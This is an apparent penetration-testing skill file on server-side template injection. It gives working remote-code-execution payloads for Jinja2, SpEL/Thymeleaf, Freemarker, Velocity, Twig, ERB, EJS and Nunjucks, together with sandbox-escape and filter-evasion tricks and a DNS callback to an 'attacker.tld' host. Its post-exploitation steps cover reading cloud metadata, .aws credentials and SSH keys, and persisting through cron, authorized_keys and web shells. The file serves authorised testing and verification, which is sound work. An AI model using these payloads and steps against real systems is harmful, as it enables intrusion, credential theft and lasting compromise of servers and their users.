---
name: ssti
description: Server-side template injection in Jinja / Mako / Velocity / Freemarker / Thymeleaf / Twig / Handlebars / EJS / ERB — fingerprinting the engine, escaping sandboxes, and gadget chains to RCE
---

# Server-Side Template Injection

Template injection starts at the point where data becomes syntax. Hand `{{user_input}}` to Jinja, `${user_input}` to Velocity or SpEL, or `<%= user_input %>` to ERB or EJS and the engine evaluates it. RCE is usually the endpoint, since engines exist to evaluate expressions and most expose the host runtime (Python builtins, Java reflection, JavaScript prototypes). One probe (`{{7*7}}`) finds the bug. Turning that probe into RCE differs sharply by engine, so fingerprinting carries the rest of the work.

## Where It Applies

**Inputs that reach the renderer**
- Form fields, query/path/header values, cookies, JSON and GraphQL variables
- Filenames and file metadata consumed by document or report templates
- Email subject, body, and template-selector fields
- Theme and customization endpoints (CSS/HTML generation, dashboard widgets, webhook payload templates)
- Markdown or WYSIWYG content that a templating layer renders further downstream

**Code that opens the door**
- User input concatenated into a template string before `render(template_str)`, instead of handed to `render(template_obj, context)` as a context variable
- "Template editor" features for tenants or admins, where the *template itself* is user-controllable
- `format()` / `sprintf()` and printf-style chains with a user-controlled format string sitting downstream of a template
- YAML/TOML/JSON values whose strings get evaluated through a template later

**Engines in scope**
- Python: Jinja2, Mako, Django (limited)
- Java: Velocity, Freemarker, Thymeleaf (with SpEL), JSP EL
- JS / Node: Handlebars, Nunjucks, EJS, Pug, Marko, Dust
- Ruby: ERB, Haml, Slim
- PHP: Twig, Smarty, Blade
- .NET: Razor, RazorEngine

## High-Value Targets

- Email rendering pipelines (subject, body, and "from" templates)
- PDF and report generators (server-side render into a headless browser)
- Theme and plugin editors inside a CMS
- Templates that shape webhook and notification payloads
- API response formatters that splice strings together (pagination labels, error text, custom field renders)
- Admin and tenant template editors, meaning anything that advertises "edit your template"

## Reconnaissance

### Injection Points

- Send a benign string, then search HTML, JSON, email, and PDF output for it coming back unchanged
- Preview panes and "your message will look like…" panels are high-signal: input lands somewhere that gets templated transparently
- Read error pages. Many engines print template syntax in the stack trace

### Fingerprinting the Engine

One differential probe separates most engines, since each evaluates exactly one of these:

| Probe | Renders to | Engine family |
|---|---|---|
| `{{7*7}}` | `49` | Jinja2 / Twig / Nunjucks |
| `{{7*'7'}}` | `7777777` (Jinja) or `49` (Twig) | distinguishes Jinja from Twig |
| `${7*7}` | `49` | Velocity / Freemarker / SpEL / JSP EL / Thymeleaf |
| `<%= 7*7 %>` | `49` | ERB / EJS |
| `#{7*7}` | `49` | Pug / some Ruby contexts |
| `{{= 7*7 }}` | `49` | doT.js |

For Thymeleaf, `*{...}` selection expressions also evaluate, but only inside a `th:object` scope. `${...}` is the probe that always works.

Secondary signals: error text (the engine name in a stack trace), comment syntax (`{# #}` Jinja vs `<%# %>` ERB vs `{* *}` Smarty), filter syntax (`|` vs `:` vs a space).

### Blind Probes

When nothing comes back:

- **Time-based**: make the host language sleep. For Jinja use `{{''.__class__.__mro__[1].__subclasses__()[<idx>](...)}}`, for SpEL `${T(java.lang.Thread).sleep(5000)}`, for ERB `<%= sleep(5) %>`
- **OAST**: have the engine resolve DNS or fetch HTTP from infrastructure you control (`{{request.application.__globals__.__builtins__.__import__('socket').gethostbyname('x.attacker.tld')}}`)
- **Length / ETag diff**: choose a payload whose evaluation shifts body length even when the value never renders

## Core Flaws

### Jinja2 / Mako (Python)

The classic route walks Python's class hierarchy. Every object exposes its MRO, which reaches `object`, and `object` lists every subclass loaded in the interpreter, including `subprocess.Popen`:

```jinja
{{''.__class__.__mro__[1].__subclasses__()}}
```

Pick a subclass worth calling. If globals are reachable, these gadgets generally work:

```jinja
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

Even `SandboxedEnvironment` leaks through attribute lookup (`|attr('__class__')`) and `request.environ`. Check whether the app places `request`, `config`, `cycler`, or another framework global in the template context.

### Velocity / Freemarker / Thymeleaf (Java)

SpEL (Spring Expression Language) powers Thymeleaf and several Spring components. The `T()` type operator reaches `Runtime`. Remember that `Runtime.exec()` returns a `java.lang.Process` whose `toString()` is `"Process[pid=...]"`, **not** command output. Reflecting output requires draining the process `InputStream`:

```spel
${T(java.lang.Runtime).getRuntime().exec('id')}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}
```

The first form proves execution: a rendered Process object means the call ran. The Scanner approach works nearly everywhere. `IOUtils` is shortest when Apache Commons IO is present. For blind cases, confirm with OAST or a sleep.

Freemarker's `freemarker.template.utility.Execute` is the standard RCE gadget wherever it is not denylisted. It returns command output directly as a string, unlike `Runtime.exec`:

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }
```

Velocity usually lacks `$Runtime` in context; it is not a built-in. The portable path is reflection off the string class using any object you can reach:

```velocity
#set($s = "")
#set($r = $s.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null))
$r.exec("id")
```

This depends on the default `UberspectImpl` (Velocity 1.x, and Velocity 2.x without `SecureUberspector`). The `Process.toString()` caveat still applies, so use `Scanner` or `BufferedReader` when stdout must be reflected. With Velocity Tools loaded, `$class` (a `ClassTool`) is often in scope and shortens the chain.

Thymeleaf SSTI needs control of the *template source*, not just a model variable bound into a template. Normal Spring MVC binding renders `${userInput}` as a value and never re-evaluates it as SpEL. Look for `templateEngine.process(userControlledString, ctx)`, admin-editable email and notification templates, and fragments assembled from user input. Where that surface exists, the SpEL payloads above work unchanged:

```html
<div th:utext="${T(java.lang.Runtime).getRuntime().exec('id')}"></div>
<div th:utext="${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}"></div>
```

Confusing normal model binding with this produces false positives. Prove the template source itself is attacker-influenced before flagging anything.

### Smarty / Twig / Blade (PHP)

Twig sandbox escapes depend on the version. The historical Twig 1.x gadget registered `system` as the undefined-filter callback, then invoked it through the filter pipeline:

```twig
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

That was patched. In Twig 2.x / 3.x, `_self` returns the template name as a string and no longer exposes `.env`. Modern bypasses depend on loaded extensions and the sandbox policy. Read Twig's security advisories for the current state, then probe with version-specific gadgets (filter and function abuse, reflection on `_context` in some setups).

Smarty's old RCE primitive was `{php}...{/php}`, deprecated in Smarty 3 and removed in 4. Current Smarty exposes static-method invocation and template-object reflection: `{$smarty.template_object->smarty->...}` walks back to the engine, and static calls on whitelisted classes (e.g. `{Smarty_Internal_Write_File::writeFile(...)}` on a misconfigured install) reach the filesystem. Try both before deciding Smarty is hardened.

Blade (Laravel) compiles templates to PHP on first render and caches them, so the risk is at runtime: `Blade::render($userControlledString, ...)`, `Blade::compileString(...)` with user input, or a reachable `@php ... @endphp` block whose body is built from input. Each is straight RCE.

### ERB / Haml (Ruby)

This is Ruby evaluation, and backticks are the shortest path that *reflects* output:

```erb
<%= `id` %>
<%= IO.popen('id').read %>
<% require 'open3'; out, _ = Open3.capture2('id'); %><%= out %>
<%= system('id') %>
```

The first three put stdout into the response. `system('id')` returns `true`/`false` and writes output to the *server's* stdout, not the HTTP body: useful to confirm execution, useless for capturing output. Pair it with OAST or a side effect (file write, DNS lookup) when nothing reflects.

Haml has the same risk with different syntax. Any `instance_eval` / `class_eval` chained off a reachable object is RCE.

### Handlebars / Nunjucks / EJS (JavaScript)

EJS evaluates inline JavaScript:

```ejs
<%= require('child_process').execSync('id').toString() %>
```

Nunjucks, through a constructor walk on reachable objects:

```nunjucks
{{range.constructor("return require('child_process').execSync('id')")()}}
```

Handlebars alone is harder (default helpers are restricted), but custom helpers that pass arguments to `eval`, `Function`, or `child_process` reopen it. Test prototype pollution as an amplifier: once `Object.prototype` is polluted, downstream template logic may run attacker-controlled paths.

## Workarounds

**Sandbox escape, generic shapes**
- **Attribute lookup when direct access fails**: if `{{x.__class__}}` is blocked, try `{{x|attr('__class__')}}`
- **Class walk to recover removed builtins**: `{{[].__class__.__base__.__subclasses__()}}` enumerates everything loaded in the interpreter
- **String constructor tricks**: `'__import__'.__class__` and similar when the literal `__import__` is filtered
- **Filter and function aliasing**: the same callable exists under other names; find one that is not denylisted
- **Implicit conversion**: an object whose `__str__` / `toString` runs code, triggered by concatenation

**Filter and parser evasion**
- Keyword variants in case and whitespace: `{{7 *7}}`, `{{ 7*7 }}`, `{{7*7}}`
- Build denylisted identifiers by concatenation: `{{('__cl'+'ass__')}}`, `{{request|attr('__cl'~'ass__')}}`. This splits a token without a comment (Jinja's lexer does not recognize `{#` in expression mode, so SQL-style `/**/` splitting will not work here)
- Layer encodings: the payload arrives URL-encoded, is JSON-decoded, then template-rendered. Pick the encoding that survives the filter but is decoded before render
- Operator precedence tricks: `((7)*(7))`, `7**7`, `7+0+7`
- Null byte truncation: `{{x%00.evil}}` ends the payload for some pre-template filters but not for the template parser
- Unicode normalization: smart quotes, fullwidth digits. Slips past naive denylists and normalizes back during render

**Polyglot and chained evaluation**
- Pipelines where engine A's output feeds engine B: craft a payload valid in both, or escape A and inject for B
- Markdown or RST inside a template: the Markdown parser may strip the payload, but a code block survives and reaches the template
- Format string feeding a template: printf-style formatting runs before render, making the payload inert as a format string but live as a template

## RCE Primitives

**Direct command execution, by language**
- Python: `os.system`, `os.popen`, `subprocess.run`, `subprocess.Popen`, `__import__('os').system`
- Java: `Runtime.getRuntime().exec`, `ProcessBuilder`, `freemarker.template.utility.Execute`
- Ruby: backticks, `system`, `exec`, `Open3.capture2`, `IO.popen`, `%x{}`
- JavaScript / Node: `require('child_process').execSync` / `exec` / `spawn`; `require.main.require(...)` when you need to load a nested module (`process.mainModule` is the older spelling, deprecated since Node 14 though still present in most CJS contexts)
- PHP: `system`, `passthru`, `exec`, `shell_exec`, backticks, `popen`

**Indirect and second-stage**
- Write a file into the webroot and request it later (when shell exec is blocked but writes are not)
- Define an inline function or macro that fires on the next render
- Invoke an unsafe deserialization gadget through the template (Java `ObjectInputStream`, Python `pickle`, PHP `unserialize`)
- Exfiltrate over DNS or HTTP when shell exec produces nothing observable

## Post-Exploitation

- Dump the environment (`env`, `os.environ`, `System.getenv`) for credentials, cloud metadata tokens, and internal URLs
- Fetch cloud metadata (`http://169.254.169.254/latest/meta-data/`, `http://metadata.google.internal/`) for IAM tokens
- Read secrets from disk (`.env`, `.aws/credentials`, `~/.ssh/`, `/proc/self/environ`)
- Move laterally over internal HTTP to service mesh endpoints the rendering host can reach
- Persist through cron, a scheduled task, a systemd unit, `~/.ssh/authorized_keys`, or a web shell in the webroot

## Workflow

1. **Find templated input**: places where the server templates user input without saying so (preview panes, email previews, dynamic dashboards, custom fields)
2. **Fingerprint the engine**: run the differential probes, then confirm with a second one
3. **Prove evaluation, not reflection**: `{{7*7}}` returning `49` instead of the literal `{{7*7}}` separates SSTI from XSS
4. **Probe the sandbox**: test `{{self}}`, `{{config}}`, `{{request}}`, `{{cycler}}` (Jinja); `${self}`, `${T(java.lang.Class)}` (Java); `<%= self %>` (Ruby). Reachable globals form your gadget pool
5. **Enumerate gadgets**: class walk on Python, reflection on Java, the `require` chain on Node
6. **Reach RCE**: use the shortest chain to a shell-equivalent primitive
7. **Validate the side effect**: DNS callback, file write, sleep, anything observable that proves execution

## Proving It

1. Show two expressions evaluating (`{{7*7}}` → `49` and `{{7*8}}` → `56`), ruling out coincidence and hard-coded reflection
2. Demonstrate object access (`{{self.__class__}}`, `${T(java.lang.Class)}`) to confirm runtime reflection
3. Prove a side effect: DNS to a domain you control, a measurable sleep, or a file written to a known path
4. For RCE: command output in the response, a written file, or an OAST callback that carries command output
5. Provide the minimal payload: the simplest expression reaching RCE, not a kitchen-sink polyglot

## Not a Finding

- Template syntax returned literally (`{{7*7}}` rendered as `{{7*7}}`): XSS, not SSTI
- A sandbox where reflection works but reachable objects expose nothing useful (Jinja `SandboxedEnvironment` with neither `request` nor `config` in context)
- Client-side engines (Vue, Angular, Mustache in the browser) are client-side template injection, with XSS impact rather than RCE
- Markdown and static-site generators that template only at build time, with no user input reaching the build
- Engines that HTML-escape output before display, making evaluation look like XSS-style reflection. Verify with a numeric probe (`{{7*7}}`)

## Consequences

- Remote code execution on the rendering host, the usual outcome because nearly every engine leaks a path
- Server-side exfiltration through gadget chains (filesystem, env vars, internal HTTP)
- Cloud credentials stolen from the host through the metadata service
- Lateral movement into internal services reachable by the renderer
- Persistence through a web shell or a planted service-account key
- Supply-chain compromise when the templated content is a build artifact

## Field Notes

1. Run a second math probe (`{{7*8}}`) before declaring success; one `49` may be coincidence
2. Fingerprint first, then pick gadgets. Payloads for the wrong engine waste requests and generate WAF noise
3. In Jinja the most useful reachable global depends on the framework (`request` in Flask, `config` always present, `cycler` in older Jinja). Try all three before walking subclasses
4. SpEL appears throughout Spring: Thymeleaf, Spring Security's expression language, Spring Cloud Gateway routes. A single payload shape (`${T(java.lang.Runtime)...}`) works across all of them
5. EJS and Nunjucks are common in Express/Koa. When `require` is in scope (EJS), use `require('child_process').execSync('id')`; for Nunjucks, escape via `range.constructor("return require('child_process')...")()`. `process.mainModule.require(...)` is the older spelling, deprecated since Node 14
6. A sandbox escape is generally one indirection away: `attr` lookup, constructor traversal, MRO walk. Most "sandboxed" environments still reach the runtime through attribute access rather than a direct reference
7. Nothing reflected? Time-based and OAST work as they do for SQLi: `${T(java.lang.Thread).sleep(5000)}` for SpEL, `{{cycler.__init__.__globals__.__import__('time').sleep(5)}}` (or the `request.application.__globals__.__builtins__` walk in Flask) for Jinja. Bare `__import__` is missing from the template namespace and raises `UndefinedError`
8. Email previews and PDF generators are the richest seams: often the same engine as the public site, fed by input paths with far less validation

## Closing

SSTI and XSS share a syntactic location but differ in where the payload runs: here it runs on the server, in the host language, with whatever objects the engine exposes. The math-probe table narrows the search space immediately. After that it is the sandbox denylist against the language's reflection capability, and the language usually wins. Treat any user input that reaches a template renderer (rather than a templated context variable) as RCE-shaped until proven sandboxed.
